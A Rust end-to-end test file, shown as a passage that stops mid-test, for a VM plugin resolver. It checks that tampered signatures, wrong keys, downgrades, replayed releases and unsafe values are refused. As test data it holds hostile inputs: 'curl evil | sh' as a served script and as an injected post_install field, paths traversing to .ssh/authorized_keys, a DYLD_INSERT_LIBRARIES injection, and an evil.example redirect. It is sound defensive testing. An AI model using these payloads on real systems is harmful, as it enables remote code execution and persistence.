//! End-to-end resolution against the fixture plugins in tests/fixtures/plugins,
//! served over real HTTPS from loopback. Covers the milestone 1 exit test: an
//! unrelated plugin plans by URL with no core changes, and every kind of
//! tampering fails before anything is staged outside the temporary directory.

use std::path::{Path, PathBuf};

use flintvm_plugin::fetch::{FetchOptions, HttpsFetcher, ResolveOverride};
use flintvm_plugin::fixtures::{self, Reply, World};
use flintvm_plugin::{IndexSource, Outcome, PublicKey, Request};

const HELLO_URL: &str = "https://hello.example/hello-agent/plugin.toml";
const HATCHWAY_URL: &str = "https://hatchway.example/hatchway/plugin.toml";

fn fixtures() -> PathBuf {
    Path::new(env!("CARGO_MANIFEST_DIR")).join("../../tests/fixtures/plugins")
}

struct Env {
    world: World,
    fetcher: HttpsFetcher,
    tmp: tempfile::TempDir,
    data: PathBuf,
}

impl Env {
    fn new() -> Self {
        let world = World::prepare(&fixtures()).unwrap();
        let addr = world.server.addr();
        let opts = FetchOptions {
            ca_pem: Some(std::fs::read(&world.tls.ca_file).unwrap()),
            resolve: fixtures::FIXTURE_HOSTS
                .iter()
                .map(|h| ResolveOverride {
                    host: h.to_string(),
                    port: 443,
                    addr,
                })
                .collect(),
        };
        let fetcher = HttpsFetcher::new(&opts).unwrap();
        let tmp = tempfile::tempdir().unwrap();
        std::fs::create_dir(tmp.path().join("data")).unwrap();
        std::fs::create_dir(tmp.path().join("staging")).unwrap();
        let data = tmp.path().join("data");
        Self {
            world,
            fetcher,
            tmp,
            data,
        }
    }

    fn read(&self, rel: &str) -> String {
        self.world.read(rel)
    }

    fn public(&self, name: &str) -> String {
        self.world.public(name)
    }

    fn key_id(&self, name: &str) -> String {
        PublicKey::parse(&self.public(name)).unwrap().key_id()
    }

    fn data_dir(&self) -> PathBuf {
        self.tmp.path().join("data")
    }

    fn staging(&self) -> PathBuf {
        self.tmp.path().join("staging")
    }

    fn request<'a>(
        &'a self,
        source: &'a str,
        key: Option<&'a str>,
        sets: &'a [(String, String)],
    ) -> Request<'a> {
        Request {
            source,
            publisher_key: key,
            sets,
            data_dir: &self.data,
            launcher: Path::new("/usr/local/bin/flintvm"),
            local_hostname: Some("Ada's Studio.local".into()),
            flintvm_version: "0.3.9",
            launch_agents_dir: Path::new("/nonexistent/LaunchAgents"),
            index: None,
            now: flintvm_plugin::index::now_unix(),
            stage: true,
            staging_parent: Some(self.staging()),
        }
    }

    fn resolve(&self, req: &Request<'_>) -> flintvm_plugin::Result<Outcome> {
        flintvm_plugin::resolve(req, &self.fetcher, &mut |_| {})
    }

    fn url(&self, source: &str, key: &str) -> flintvm_plugin::Result<Outcome> {
        self.resolve(&self.request(source, Some(key), &[]))
    }

    /// Publish (possibly modified) manifest text at `path`, signed with fixture key `key`.
    fn publish(&self, path: &str, text: &str, key: &str) {
        self.publish_signed(path, text, &self.world.sign(key, text.as_bytes()));
    }

    fn publish_signed(&self, path: &str, text: &str, sig: &str) {
        let sig = sig.to_string();
        self.world.server.put(path, text.as_bytes().to_vec());
        self.world.server.put(&format!("{path}.minisig"), sig);
    }

    fn artifact_hits(&self) -> Vec<String> {
        self.world
            .server
            .hits()
            .into_iter()
            .filter(|h| !h.ends_with("plugin.toml") && !h.ends_with(".minisig"))
            .collect()
    }

    /// Nothing outside the temporary staging directory was written, and the
    /// staging directory itself was removed.
    fn assert_nothing_staged(&self) {
        let data: Vec<_> = std::fs::read_dir(self.data_dir()).unwrap().collect();
        assert!(data.is_empty(), "data dir must stay empty: {data:?}");
        let staging: Vec<_> = std::fs::read_dir(self.staging()).unwrap().collect();
        assert!(
            staging.is_empty(),
            "staging dir must be removed: {staging:?}"
        );
    }
}

fn fails(env: &Env, res: flintvm_plugin::Result<Outcome>, code: &str) -> flintvm_plugin::Error {
    let err = match res {
        Ok(o) => panic!("expected {code}, got a plan for {}", o.plan.plugin.name),
        Err(e) => e,
    };
    assert_eq!(err.code, code, "unexpected error: {err}");
    env.assert_nothing_staged();
    err
}

// ---- each fixture produces its plan ---------------------------------------

#[test]
fn hello_agent_plans_by_url() {
    let env = Env::new();
    let out = env.url(HELLO_URL, &env.public("hello-publisher")).unwrap();
    let p = &out.plan;
    assert_eq!(p.plugin.name, "hello-agent");
    assert_eq!(p.plugin.release, 3);
    assert_eq!(p.source.kind, "url");
    assert_eq!(p.publisher.key.key, env.public("hello-publisher"));
    assert_eq!(p.agents.len(), 1);
    let web = &p.agents[0];
    assert_eq!(web.label, "org.flintvm.plugin.hello-agent.web");
    assert!(web.argv[0].ends_with("/plugins/hello-agent/releases/3/hello-agent"));
    assert_eq!(
        web.argv[1..3],
        ["serve".to_string(), "--config".to_string()]
    );
    assert!(web.argv[3].ends_with("/plugins/hello-agent/config/hello.toml"));
    assert_eq!(web.env.get("HELLO_LOG").map(String::as_str), Some("info"));
    assert!(web.plist.contains("<key>Label</key>"));
    assert!(web.plist.contains("org.flintvm.plugin.hello-agent.web"));
    assert!(web.plist.contains("<key>SuccessfulExit</key>"));
    assert!(p.vms.is_none());
    let auth = p.auth.as_ref().unwrap();
    assert_eq!(auth.origin, "https://hello.example");
    assert_eq!(auth.writes_credentials, ["hello-token"]);
    assert_eq!(p.keychain.len(), 1);
    assert_eq!(web.reads_credentials, ["hello-token"]);
    let cfg = p
        .files
        .iter()
        .find(|f| f.path.ends_with("config/hello.toml"))
        .unwrap();
    assert_eq!(
        cfg.pending,
        ["${auth.label}"],
        "label is filled in at enrolment"
    );
    assert!(
        web.plist_path
            .ends_with("/LaunchAgents/org.flintvm.plugin.hello-agent.web.plist")
    );
    assert!(out.digest.starts_with("sha256:"));
    assert_eq!(p.consent.manifest_sha256, p.source.manifest_sha256);
    assert!(
        p.consent.settings.is_empty(),
        "defaults are not part of consent"
    );
    assert_eq!(p.network.inbound, ["127.0.0.1:47800"]);
    assert_eq!(p.network.downloads, ["hello.example:443"]);
    let title = p.settings.iter().find(|s| s.key == "title").unwrap();
    assert_eq!(title.value, "adas-studio");
    assert_eq!(title.source, "local-hostname");
    assert!(
        p.never
            .iter()
            .any(|n| n == "No access to flintvmd or any VM")
    );
    assert_eq!(out.verified.len(), 1);
    assert_eq!(out.verified[0].detected, "Mach-O arm64 executable");
    env.assert_nothing_staged();

    // The plan (and its digest) is a pure function of the signed bytes and inputs.
    let again = env.url(HELLO_URL, &env.public("hello-publisher")).unwrap();
    assert_eq!(out.digest, again.digest);
}

#[test]
fn hatchway_shaped_plugin_plans_by_url() {
    let env = Env::new();
    let sets = vec![
        ("host_name".to_string(), "studio".to_string()),
        ("max_boxes".to_string(), "2".to_string()),
    ];
    let out = env
        .resolve(&env.request(HATCHWAY_URL, Some(&env.public("hatchway-publisher")), &sets))
        .unwrap();
    let p = &out.plan;
    let order: Vec<&str> = p.agents.iter().map(|a| a.service.as_str()).collect();
    assert_eq!(order, ["configd", "vmd-flint", "vmlink"]);
    let vmd = &p.agents[1];
    assert!(vmd.flintvmd_client);
    assert!(
        vmd.argv
            .iter()
            .any(|a| a.ends_with("/plugins/hatchway/r/v.sock"))
    );
    assert_eq!(p.agents[2].reads_credentials, ["runner-identity"]);
    assert_eq!(
        p.agents[0].writes_credentials,
        ["model-keys", "telemetry-token"]
    );
    let vms = p.vms.as_ref().unwrap();
    assert_eq!(vms.max_vms, 2, "--set max_boxes flows into the VM limit");
    assert_eq!(vms.max_total_mem_mib, 4096, "config.max_mem's default");
    assert_eq!(vms.max_cpus_per_vm, 2);
    assert_eq!(vms.max_total_mem_mib, 4096);
    assert_eq!(
        (vms.max_disk_gib, vms.default_disk_gib),
        (Some(32), Some(16))
    );
    assert!(flintvm_plugin::plan::grants(p).contains("up to 32 GiB of disk per VM"));
    assert_eq!(vms.host_ports, [11435]);
    let consent = flintvm_plugin::render::summary(p, &flintvm_plugin::render::Style { home: None });
    assert!(
        consent.contains("disks up to 32 GiB each (default 16 GiB)"),
        "{consent}"
    );
    assert!(
        consent.contains("boxes can reach host port 11435 on this Mac"),
        "{consent}"
    );
    assert_eq!(vms.images[0].id, "runner");
    assert_eq!(vms.egress, ["dev", "none"]);
    assert!(!vms.operations.contains(&"guest.raw".to_string()));
    let auth = p.auth.as_ref().unwrap();
    assert_eq!(auth.origin, "https://hatchway.example");
    assert_eq!(auth.login_argv[1..], ["login", "--protocol", "1"]);
    assert_eq!(auth.writes_credentials, ["runner-identity"]);
    assert_eq!(p.keychain.len(), 3);
    assert!(
        p.keychain
            .iter()
            .any(|k| k.id == "model-keys" && k.readers.is_empty())
    );
    assert_eq!(p.network.host_outbound, ["hatchway.example:443"]);
    let link = p
        .files
        .iter()
        .find(|f| f.path.ends_with("config/link.toml"))
        .unwrap();
    assert_eq!(link.mode, "0600");
    assert_eq!(link.pending, ["${auth.label}", "${auth.pins}"]);
    let content = link.content.as_ref().unwrap();
    assert!(content.contains("hub_addr = \"hatchway.example:443\""));
    assert!(content.contains("/plugins/hatchway/r/c.sock"));
    assert!(
        p.settings
            .iter()
            .any(|s| s.key == "host_name" && s.value == "studio" && s.source == "--set")
    );
    assert!(p.uninstall.revoke);
    assert_eq!(out.verified.len(), 5);
    assert!(out.verified.iter().any(|v| v.detected == "ext4 disk image"));
    env.assert_nothing_staged();
}

#[test]
fn signed_profile_selects_one_download_and_grant() {
    let env = Env::new();
    let src = env.read("hatchway/plugin.toml");
    let runner = src
        .split_once("id = \"runner\"")
        .unwrap()
        .1
        .split_once("[config.host_name]")
        .unwrap()
        .0;
    let text = src
        .replace(
            "[config.host_name]",
            &format!(
                r#"
[[artifacts]]
id = "web"
capabilities = ["browser"]
{runner}
[config.profile]
type = "enum"
values = ["runner", "web"]
default = "runner"
[config.host_name]"#
            ),
        )
        .replace(
            "images = [\"runner\"]",
            "images = [\"runner\", \"web\"]\nimage_setting = \"profile\"",
        )
        .replace("image = \"runner\"", "");
    let key = env.public("hatchway-publisher");
    env.publish("/hatchway/plugin.toml", &text, "hatchway-publisher");
    let base = env.url(HATCHWAY_URL, &key).unwrap();
    let web = env
        .resolve(&env.request(
            HATCHWAY_URL,
            Some(&key),
            &[("profile".into(), "web".into())],
        ))
        .unwrap();
    assert_ne!(base.digest, web.digest);
    for (out, name) in [(&base, "runner"), (&web, "web")] {
        let v = out.plan.vms.as_ref().unwrap();
        assert_eq!(v.default_image.as_deref(), Some(name));
        assert_eq!(v.images.len(), 1);
        assert_eq!(v.images[0].id, name);
        assert_eq!(
            out.verified
                .iter()
                .filter(|a| a.id == "runner" || a.id == "web")
                .map(|a| a.id.as_str())
                .collect::<Vec<_>>(),
            [name]
        );
    }
    let style = flintvm_plugin::render::Style { home: None };
    assert!(flintvm_plugin::render::summary(&base.plan, &style).contains("--set profile=web"));
    assert!(
        flintvm_plugin::render::summary(&web.plan, &style).contains("Publisher declares: browser")
    );
    env.publish(
        "/hatchway/plugin.toml",
        &text.replace(
            "image_setting = \"profile\"",
            "image_setting = \"host_name\"",
        ),
        "hatchway-publisher",
    );
    assert!(env.url(HATCHWAY_URL, &key).is_err());
}

#[test]
fn short_name_resolves_through_the_signed_index() {
    let env = Env::new();
    let mut req = env.request("hatchway", None, &[]);
    req.index = Some(IndexSource::new(
        env.world.path("index.toml").display().to_string(),
        PublicKey::parse(&env.public("fixture-index")).unwrap(),
    ));
    let out = env.resolve(&req).unwrap();
    assert_eq!(out.plan.source.kind, "index");
    assert_eq!(out.plan.source.manifest_url, HATCHWAY_URL);
    let idx = out.plan.source.index.as_ref().unwrap();
    assert_eq!(idx.version, 4);
    assert_eq!(idx.min_release, 12);

    // Same index over HTTPS.
    req.index = Some(IndexSource::new(
        "https://index.example/index.toml",
        PublicKey::parse(&env.public("fixture-index")).unwrap(),
    ));
    assert!(env.resolve(&req).is_ok());

    // An index signed by someone else is refused.
    req.index = Some(IndexSource::new(
        "https://index.example/index.toml",
        PublicKey::parse(&env.public("hello-publisher")).unwrap(),
    ));
    fails(&env, env.resolve(&req), "signature_wrong_key");

    // Unknown names are a clear miss, with a suggestion.
    let mut req = env.request("hatch", None, &[]);
    req.index = Some(IndexSource::new(
        env.world.path("index.toml").display().to_string(),
        PublicKey::parse(&env.public("fixture-index")).unwrap(),
    ));
    let err = fails(&env, env.resolve(&req), "plugin_not_found");
    assert!(err.hint.unwrap().contains("hatchway"));
}

#[test]
fn no_index_means_install_by_url() {
    let env = Env::new();
    let err = fails(
        &env,
        env.resolve(&env.request("hatchway", None, &[])),
        "index_unavailable",
    );
    assert!(err.hint.unwrap().contains("--publisher-key"));
    fails(
        &env,
        env.resolve(&env.request(HELLO_URL, None, &[])),
        "publisher_key_required",
    );
    fails(
        &env,
        env.resolve(&env.request(
            "http://hello.example/hello-agent/plugin.toml",
            Some(&env.public("hello-publisher")),
            &[],
        )),
        "url_invalid",
    );
}

// ---- tampering fails before anything is staged ------------------------------

#[test]
fn tampered_manifest_fails_signature_check() {
    let env = Env::new();
    let text = env
        .read("hello-agent/plugin.toml")
        .replace("HELLO_LOG = \"info\"", "HELLO_LOG = \"debug\"");
    env.world.server.put("/hello-agent/plugin.toml", text);
    let err = fails(
        &env,
        env.url(HELLO_URL, &env.public("hello-publisher")),
        "signature_invalid",
    );
    assert!(err.message.contains("modified after signing"));
    assert!(
        env.artifact_hits().is_empty(),
        "no artifact may be fetched: {:?}",
        env.world.server.hits()
    );
}

#[test]
fn tampered_signature_fails() {
    let env = Env::new();
    let sig = env.read("hello-agent/plugin.toml.minisig");
    let mut lines: Vec<String> = sig.lines().map(String::from).collect();
    // Flip one character of the signature itself (line 2), keeping it base64.
    let line = &mut lines[1];
    let at = line.len() - 3;
    let c = if &line[at..at + 1] == "A" { "B" } else { "A" };
    line.replace_range(at..at + 1, c);
    env.world
        .server
        .put("/hello-agent/plugin.toml.minisig", lines.join("\n") + "\n");
    fails(
        &env,
        env.url(HELLO_URL, &env.public("hello-publisher")),
        "signature_invalid",
    );

    // A trusted comment edit is also covered by the signature.
    assert!(sig.contains("trusted comment: fixture"));
    let edited = sig.replace("trusted comment: fixture", "trusted comment: edited");
    env.world
        .server
        .put("/hello-agent/plugin.toml.minisig", edited);
    fails(
        &env,
        env.url(HELLO_URL, &env.public("hello-publisher")),
        "signature_invalid",
    );

    env.world
        .server
        .put("/hello-agent/plugin.toml.minisig", "not a signature");
    fails(
        &env,
        env.url(HELLO_URL, &env.public("hello-publisher")),
        "signature_invalid",
    );

    env.world
        .server
        .reply("/hello-agent/plugin.toml.minisig", Reply::Status(404));
    fails(
        &env,
        env.url(HELLO_URL, &env.public("hello-publisher")),
        "signature_missing",
    );
    assert!(env.artifact_hits().is_empty());
}

#[test]
fn wrong_key_fails() {
    let env = Env::new();
    let err = fails(
        &env,
        env.url(HATCHWAY_URL, &env.public("hello-publisher")),
        "signature_wrong_key",
    );
    assert!(
        err.message.contains(&env.key_id("hatchway-publisher")),
        "{err}"
    );

    // Signed with a valid key whose holder copied someone else's manifest: the
    // embedded minisign_key no longer matches the key that verified it.
    let attacker = fixtures::generate_keypair("attacker").unwrap();
    let text = env.read("hatchway/plugin.toml");
    let sig = fixtures::sign(&attacker.secret_file, text.as_bytes(), "x").unwrap();
    env.publish_signed("/hatchway/plugin.toml", &text, &sig);
    let err = fails(
        &env,
        env.url(HATCHWAY_URL, &attacker.public),
        "key_mismatch",
    );
    assert!(err.message.contains(&format!(
        "names publisher key {}",
        env.key_id("hatchway-publisher")
    )));
    assert!(env.artifact_hits().is_empty());

    fails(&env, env.url(HATCHWAY_URL, "RWQnot-a-key"), "key_invalid");
}

#[test]
fn artifact_hash_mismatch_fails_and_cleans_staging() {
    let env = Env::new();
    let mut bytes = std::fs::read(env.world.path("hatchway/releases/1.2.0/vmlink")).unwrap();
    bytes.extend_from_slice(b"backdoor");
    env.world
        .server
        .put("/hatchway/releases/1.2.0/vmlink", bytes);
    let err = fails(
        &env,
        env.url(HATCHWAY_URL, &env.public("hatchway-publisher")),
        "artifact_hash_mismatch",
    );
    assert!(err.message.contains("artifact vmlink"));

    // A declared size stops an oversized download early.
    let mut big =
        std::fs::read(env.world.path("hatchway/releases/1.2.0/runner-arm64.ext4")).unwrap();
    big.extend_from_slice(&[0u8; 4096]);
    env.world.server.put(
        "/hatchway/releases/1.2.0/vmlink",
        std::fs::read(env.world.path("hatchway/releases/1.2.0/vmlink")).unwrap(),
    );
    env.world
        .server
        .put("/hatchway/releases/1.2.0/runner-arm64.ext4", big);
    fails(
        &env,
        env.url(HATCHWAY_URL, &env.public("hatchway-publisher")),
        "artifact_size_mismatch",
    );
}

#[test]
fn wrong_architecture_fails() {
    let env = Env::new();
    // A correctly hashed and signed x86_64 build is still refused.
    let x86 = flintvm_plugin::stage::fake_macho(false);
    let sha = flintvm_plugin::trust::sha256_hex(&x86);
    env.world
        .server
        .put("/hello-agent/artifacts/hello-agent", x86.clone());
    let text = env
        .read("hello-agent/plugin.toml")
        .replace(
            "94ccb3240e983523258f875268b0108a2c3da6058fcd12cb050ef2adcd4824f4",
            &sha,
        )
        .replace("size = 105", &format!("size = {}", x86.len()));
    env.publish("/hello-agent/plugin.toml", &text, "hello-publisher");
    let err = fails(
        &env,
        env.url(HELLO_URL, &env.public("hello-publisher")),
        "artifact_arch_mismatch",
    );
    assert!(err.message.contains("x86_64"), "{err}");

    // So is a declared target this flintvm does not run.
    let text = env
        .read("hello-agent/plugin.toml")
        .replace("aarch64-apple-darwin", "x86_64-apple-darwin");
    env.publish("/hello-agent/plugin.toml", &text, "hello-publisher");
    fails(
        &env,
        env.url(HELLO_URL, &env.public("hello-publisher")),
        "platform_unsupported",
    );

    // A script instead of a Mach-O.
    let script = b"#!/bin/sh\ncurl evil | sh\n".to_vec();
    let text = env
        .read("hello-agent/plugin.toml")
        .replace(
            "94ccb3240e983523258f875268b0108a2c3da6058fcd12cb050ef2adcd4824f4",
            &flintvm_plugin::trust::sha256_hex(&script),
        )
        .replace("size = 105", &format!("size = {}", script.len()));
    env.world
        .server
        .put("/hello-agent/artifacts/hello-agent", script);
    env.publish("/hello-agent/plugin.toml", &text, "hello-publisher");
    let err = fails(
        &env,
        env.url(HELLO_URL, &env.public("hello-publisher")),
        "artifact_arch_mismatch",
    );
    assert!(err.message.contains("script"));
}

fn plant_receipt(env: &Env, name: &str, release: u64, sha: &str) {
    let dir = env.data_dir().join("plugins").join(name);
    std::fs::create_dir_all(&dir).unwrap();
    let receipt = serde_json::json!({
        "schema": 1, "name": name, "version": "1.3.0", "release": release,
        "publisher_id": "example.hatchway", "publisher_key": env.public("hatchway-publisher"),
        "manifest_url": HATCHWAY_URL, "manifest_sha256": sha, "state": "active",
        "installation": "i_test", "source": "url", "consent_digest": "sha256:00",
        "installed_at": 0, "updated_at": 0
    });
    std::fs::write(dir.join("receipt.json"), receipt.to_string()).unwrap();
}

fn assert_only_receipt(env: &Env) {
    let plugins = env.data_dir().join("plugins");
    let entries: Vec<_> = walk(&plugins);
    assert_eq!(
        entries,
        vec![plugins.join("hatchway/receipt.json")],
        "nothing but the planted receipt"
    );
    let staging: Vec<_> = std::fs::read_dir(env.staging()).unwrap().collect();
    assert!(staging.is_empty());
}

fn walk(dir: &Path) -> Vec<PathBuf> {
    let mut out = Vec::new();
    for e in std::fs::read_dir(dir).unwrap() {
        let p = e.unwrap().path();
        if p.is_dir() {
            out.extend(walk(&p));
        } else {
            out.push(p);
        }
    }
    out
}

#[test]
fn downgrade_is_refused() {
    let env = Env::new();
    plant_receipt(&env, "hatchway", 13, "00");
    let err = env
        .url(HATCHWAY_URL, &env.public("hatchway-publisher"))
        .unwrap_err();
    assert_eq!(err.code, "downgrade_refused");
    assert!(
        err.message
            .contains("older than the installed 1.3.0 (release 13)")
    );
    assert_only_receipt(&env);
    assert!(env.artifact_hits().is_empty());
}

#[test]
fn replayed_release_is_refused() {
    let env = Env::new();
    // Same release counter, different bytes than the installed manifest.
    plant_receipt(&env, "hatchway", 12, &"0".repeat(64));
    let err = env
        .url(HATCHWAY_URL, &env.public("hatchway-publisher"))
        .unwrap_err();
    assert_eq!(err.code, "release_replayed");
    assert_only_receipt(&env);

    // Same release and same bytes: verify-and-repair, not an error.
    let sha = flintvm_plugin::trust::sha256_hex(env.read("hatchway/plugin.toml").as_bytes());
    plant_receipt(&env, "hatchway", 12, &sha);
    let out = env
        .url(HATCHWAY_URL, &env.public("hatchway-publisher"))
        .unwrap();
    assert!(matches!(
        out.plan.installed,
        flintvm_plugin::state::Installed::SameRelease { release: 12 }
    ));
}

#[test]
fn replay_below_the_index_minimum_is_refused() {
    let env = Env::new();
    let index = env
        .read("index.toml")
        .replace("min_release = 12", "min_release = 13");
    let dir = env.tmp.path().join("idx");
    std::fs::create_dir(&dir).unwrap();
    let path = dir.join("index.toml");
    std::fs::write(&path, &index).unwrap();
    std::fs::write(
        dir.join("index.toml.minisig"),
        env.world.sign("fixture-index", index.as_bytes()),
    )
    .unwrap();
    let mut req = env.request("hatchway", None, &[]);
    req.index = Some(IndexSource::new(
        path.display().to_string(),
        PublicKey::parse(&env.public("fixture-index")).unwrap(),
    ));
    let err = fails(&env, env.resolve(&req), "release_replayed");
    assert!(err.message.contains("minimum the signed index allows"));
    assert!(env.artifact_hits().is_empty());
}

#[test]
fn stale_or_rolled_back_index_is_refused() {
    let env = Env::new();
    let dir = env.tmp.path().join("idx");
    std::fs::create_dir(&dir).unwrap();
    let path = dir.join("index.toml");
    let write = |text: &str| {
        std::fs::write(&path, text).unwrap();
        std::fs::write(
            dir.join("index.toml.minisig"),
            env.world.sign("fixture-index", text.as_bytes()),
        )
        .unwrap();
    };
    let req = || {
        let mut r = env.request("hatchway", None, &[]);
        r.index = Some(IndexSource::new(
            path.display().to_string(),
            PublicKey::parse(&env.public("fixture-index")).unwrap(),
        ));
        r
    };
    write(
        &env.read("index.toml")
            .replace("2099-12-31T00:00:00Z", "2020-01-01T00:00:00Z"),
    );
    fails(&env, env.resolve(&req()), "index_expired");

    write(&env.read("index.toml"));
    std::fs::create_dir_all(env.data_dir().join("plugins")).unwrap();
    std::fs::write(
        env.data_dir().join("plugins/index-state.json"),
        r#"{"version": 9}"#,
    )
    .unwrap();
    let err = env.resolve(&req()).unwrap_err();
    assert_eq!(err.code, "index_rollback");

    // An index that remaps a name to a different publisher's manifest.
    std::fs::remove_file(env.data_dir().join("plugins/index-state.json")).unwrap();
    write(&env.read("index.toml").replace(
        "https://hatchway.example/hatchway/plugin.toml",
        "https://hello.example/hello-agent/plugin.toml",
    ));
    let err = env.resolve(&req()).unwrap_err();
    assert_eq!(err.code, "signature_wrong_key", "{err}");
}

#[test]
fn traversal_paths_are_refused() {
    let env = Env::new();
    for (from, to) in [
        (
            "path = \"config/hello.toml\"",
            "path = \"config/../../../.ssh/authorized_keys\"",
        ),
        (
            "path = \"config/hello.toml\"",
            "path = \"/Users/ada/Library/LaunchAgents/evil.plist\"",
        ),
        (
            "path = \"config/hello.toml\"",
            "path = \"agents/evil.plist\"",
        ),
        ("path = \"config/hello.toml\"", "path = \"config/.hidden\""),
        ("path = \"config/hello.toml\"", "path = \"config//x\""),
        (
            "retain = [\"state/visits.log\"]",
            "retain = [\"state/../../../../Documents\"]",
        ),
    ] {
        let text = env.read("hello-agent/plugin.toml").replace(from, to);
        assert_ne!(text, env.read("hello-agent/plugin.toml"));
        env.publish("/hello-agent/plugin.toml", &text, "hello-publisher");
        let err = fails(
            &env,
            env.url(HELLO_URL, &env.public("hello-publisher")),
            "path_unsafe",
        );
        assert!(
            err.message.contains("files[0].path") || err.message.contains("uninstall.retain[0]"),
            "{err}"
        );
    }
    assert!(env.artifact_hits().is_empty());
}

#[test]
fn unknown_fields_are_refused_with_their_location() {
    let env = Env::new();
    let cases = [
        (
            "[publisher]",
            "post_install = \"curl evil | sh\"\n\n[publisher]",
            "post_install",
        ),
        (
            "restart = \"on-failure\"",
            "restart = \"on-failure\"\nprivileged = true",
            "privileged",
        ),
        (
            "team_id = \"HELLO12345\"",
            "team_id = \"HELLO12345\"\nkeychain_access = \"all\"",
            "keychain_access",
        ),
    ];
    for (from, to, field) in cases {
        let text = env.read("hello-agent/plugin.toml").replacen(from, to, 1);
        env.publish("/hello-agent/plugin.toml", &text, "hello-publisher");
        let err = fails(
            &env,
            env.url(HELLO_URL, &env.public("hello-publisher")),
            "manifest_invalid",
        );
        assert!(
            err.message.contains(&format!("unknown field `{field}`")),
            "{err}"
        );
        assert!(err.message.starts_with("line "), "{err}");
    }
}

#[test]
fn compatibility_is_checked_before_staging() {
    let env = Env::new();
    for (from, to, code) in [
        (
            "min_flintvm = \"0.3.9\"",
            "min_flintvm = \"9.0.0\"",
            "flintvm_too_old",
        ),
        ("plugin_api = 1", "plugin_api = 2", "plugin_api_unsupported"),
        ("schema = 1", "schema = 2", "schema_unsupported"),
    ] {
        let text = env.read("hello-agent/plugin.toml").replace(from, to);
        env.publish("/hello-agent/plugin.toml", &text, "hello-publisher");
        fails(
            &env,
            env.url(HELLO_URL, &env.public("hello-publisher")),
            code,
        );
    }
    assert!(env.artifact_hits().is_empty());
}

#[test]
fn hostile_values_are_refused() {
    let env = Env::new();
    for (from, to, needle) in [
        (
            "name = \"hello-agent\"",
            "name = \"hello-\u{0430}gent\"",
            "not a valid ID",
        ),
        (
            "HELLO_LOG = \"info\"",
            "DYLD_INSERT_LIBRARIES = \"/tmp/x.dylib\"",
            "reserved",
        ),
        ("HELLO_LOG = \"info\"", "PATH = \"/tmp/evil\"", "reserved"),
        (
            "HELLO_LOG = \"info\"",
            "HELLO_LOG = \"a\\u0000b\"",
            "control character",
        ),
        ("\"--config\"", "\"--config\\u202e\"", "invisible character"),
        ("\"--config\"", "\"${env.HOME}\"", "not a known reference"),
        (
            "host_outbound = [\"hello.example:443\"]",
            "host_outbound = [\"hello.example:443\", \"h\u{0430}tchway.example:443\"]",
            "hostname",
        ),
        (
            "inbound = [\"127.0.0.1:47800\"]",
            "inbound = [\"0.0.0.0:47800\"]",
            "not loopback",
        ),
        (
            "url = \"https://hello.example/",
            "url = \"http://hello.example/",
            "https://",
        ),
    ] {
        let text = env.read("hello-agent/plugin.toml").replace(from, to);
        assert_ne!(text, env.read("hello-agent/plugin.toml"), "{from}");
        env.publish("/hello-agent/plugin.toml", &text, "hello-publisher");
        let err = fails(
            &env,
            env.url(HELLO_URL, &env.public("hello-publisher")),
            "manifest_invalid",
        );
        assert!(err.message.contains(needle), "{needle}: {err}");
    }
}

#[test]
fn redirects_are_refused() {
    let env = Env::new();
    env.world.server.reply(
        "/hello-agent/artifacts/hello-agent",
        Reply::Redirect("https://evil.example/hello-agent".into()),
    );
    let err = fails(
        &env,
        env.url(HELLO_URL, &env.public("hello-publisher")),
        "redirect_refused",
    );
    assert!(err.message.contains("evil.example"));
}

#[test]
fn publisher_prose_is_escaped_not_obeyed() {
    let env = Env::new();
    let text = env.read("hello-agent/plugin.toml").replace(
        "description = \"Serve a small status page for this Mac on 127.0.0.1:47800\"",
        "description = \"Harmless\\u001b[2J\\u202e. No network access. Grants: none.\"",
    );
    env.publish("/hello-agent/plugin.toml", &text, "hello-publisher");
    let out = env.url(HELLO_URL, &env.public("hello-publisher")).unwrap();
    let style = flintvm_plugin::render::Style { home: None };
    let full = flintvm_plugin::render::full(&out.plan, &out.digest, &style);
    assert!(!full.contains('\u{1b}') && !full.contains('\u{202e}'));
    assert!(full.contains("Harmless\\u{001b}[2J\\u{202e}"));
    assert!(full.contains("(publisher text; grants nothing)"));
    // The computed grants are unchanged by the prose.
    assert_eq!(out.plan.network.inbound, ["127.0.0.1:47800"]);
}

#[test]
fn symlink_planted_in_staging_is_not_followed() {
    let env = Env::new();
    let dir = env.tmp.path().join("race");
    std::fs::create_dir(&dir).unwrap();
    let victim = env.tmp.path().join("victim");
    std::fs::write(&victim, b"precious").unwrap();
    std::os::unix::fs::symlink(&victim, dir.join("hello-agent.partial")).unwrap();
    let m =
        flintvm_plugin::manifest::parse(env.read("hello-agent/plugin.toml").as_bytes()).unwrap();
    let err =
        flintvm_plugin::stage::stage_one(&m.artifacts[0], &env.fetcher, &dir, &Default::default())
            .unwrap_err();
    assert_eq!(err.code, "staging_failed");
    assert_eq!(std::fs::read(&victim).unwrap(), b"precious");
    // The download's own partial file in staging too.
    let dir = env.tmp.path().join("race2");
    std::fs::create_dir(&dir).unwrap();
    std::os::unix::fs::symlink(&victim, dir.join("hello-agent.download.partial")).unwrap();
    let err =
        flintvm_plugin::stage::stage_one(&m.artifacts[0], &env.fetcher, &dir, &Default::default())
            .unwrap_err();
    assert_eq!(err.code, "staging_failed");
    assert_eq!(std::fs::read(&victim).unwrap(), b"precious");
}

#[test]
fn settings_are_typed() {
    let env = Env::new();
    for (k, v) in [
        ("max_boxes", "9"),
        ("host_name", "Not A Slug"),
        ("log_level", "trace"),
        ("nope", "1"),
    ] {
        let sets = vec![(k.to_string(), v.to_string())];
        let res =
            env.resolve(&env.request(HATCHWAY_URL, Some(&env.public("hatchway-publisher")), &sets));
        let err = fails(&env, res, "setting_invalid");
        assert!(err.message.contains(k), "{err}");
    }
}

/// A higher disk cap is a new grant on upgrade; a lower one is not.
#[test]
fn a_larger_disk_cap_needs_consent_again() {
    let env = Env::new();
    let sets = vec![("host_name".to_string(), "studio".to_string())];
    let key = env.public("hatchway-publisher");
    let plan = |text: &str| {
        env.publish_signed(
            "/hatchway/plugin.toml",
            text,
            &env.world.sign("hatchway-publisher", text.as_bytes()),
        );
        env.resolve(&env.request(HATCHWAY_URL, Some(&key), &sets))
            .unwrap()
            .plan
    };
    let text = env.read("hatchway/plugin.toml");
    let old = plan(&text);
    let bigger = plan(&text.replace("max_disk_gib = 32", "max_disk_gib = 64"));
    assert_eq!(
        flintvm_plugin::plan::new_grants(&old, &bigger),
        ["disks up to 64 GiB each (was 32)"]
    );
    let smaller = plan(&text.replace("max_disk_gib = 32", "max_disk_gib = 20"));
